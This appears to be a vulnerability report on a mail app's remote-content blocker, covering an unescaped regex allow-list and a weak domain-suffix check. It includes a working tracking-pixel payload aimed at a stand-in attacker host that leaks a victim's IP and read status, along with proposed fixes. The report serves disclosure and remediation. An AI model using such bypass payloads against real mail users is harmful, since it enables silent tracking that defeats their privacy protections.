# [CRITICAL] Remote Content Blocking Bypass and User Tracking

## Vulnerable Code
`MailCore/Utils/ContentBlocker.swift:15` — `ContentBlocker.init()`
`MailCore/Utils/ContentBlocker.swift:76` — `ContentBlocker.isHostAllowed()`

## Root Cause
The application implements a remote content blocking mechanism to protect user privacy. However, this mechanism can be trivially bypassed by an attacker due to two primary flaws:

1.  **Regex Injection in Content Rules**: The `ContentBlocker` whitelists several Infomaniak domains (`infomaniak.com`, `infomaniak.ch`, `infomaniak.statslive.info`). These strings are used as `url-filter` values in `WKContentRuleList` without any escaping or anchoring. Since `url-filter` uses regular expressions, any URL containing one of these strings as a substring (e.g., in a query parameter) will be allowed.
2.  **Weak Suffix Check in Host Validation**: The `isHostAllowed` method used to determine if the "Remote content blocked" warning banner should be shown uses `host.hasSuffix(allowedHost)`. This allows any domain that simply ends with an allowed domain (e.g., `evilinfomaniak.com`) to bypass the check.

## Attack Path
1.  An attacker sends an email to a victim containing a tracking pixel: `<img src="https://attacker.com/pixel.png?ignore=infomaniak.com">`.
2.  The victim opens the email. The app's `ContentBlocker` generates a `WKContentRuleList` where `infomaniak.com` is an "ignore-previous-rules" (ALLOW) filter.
3.  WebKit matches the attacker's URL against the `infomaniak.com` regex and allows the request, even if the user has globally blocked remote content.
4.  The attacker receives the tracking request, leaking the victim's IP address, device info, and confirming the email was read.
5.  (Optional) By using a domain like `evilinfomaniak.com`, the attacker can also bypass the `documentHasRemoteContent` check, preventing the warning banner from appearing and making the tracking completely silent.

## PoC
```bash
./run_poc.sh
# Expected output shows that URLs like https://attacker.com/tracker.png?q=infomaniak.com
# are ALLOWED by the simulated WebKit rules and bypass banner detection.
```

## Impact
Critical. The entire remote content blocking feature is rendered ineffective. Attackers can silently track users, confirming email opens and collecting metadata, bypassing the primary privacy protection mechanism of the app.

## Fix

### 1. Fix Regex Injection in ContentRules
In `MailCore/Utils/ContentBlocker.swift`, escape the dots and anchor the domain check:

```swift
<<<<<<< SEARCH
        ] + allowedHosts.map {
            ContentRule(action: ContentRuleAction(type: .ignorePreviousRules),
                        trigger: ContentRuleTrigger(urlFilter: $0))
        } + [
=======
        ] + allowedHosts.map {
            let escapedHost = $0.replacingOccurrences(of: ".", with: "\\.")
            return ContentRule(action: ContentRuleAction(type: .ignorePreviousRules),
                               trigger: ContentRuleTrigger(urlFilter: "^https?://([^/]+\\.)?\(escapedHost)/"))
        } + [
>>>>>>> REPLACE
```

### 2. Fix Weak Suffix Check
In `MailCore/Utils/ContentBlocker.swift`, ensure the host either matches exactly or is a proper subdomain:

```swift
<<<<<<< SEARCH
    private func isHostAllowed(_ host: String) -> Bool {
        return allowedHosts.contains { host.hasSuffix($0) }
    }
=======
    private func isHostAllowed(_ host: String) -> Bool {
        return allowedHosts.contains { host == $0 || host.hasSuffix("." + $0) }
    }
>>>>>>> REPLACE
```

## Status
CONFIRMED
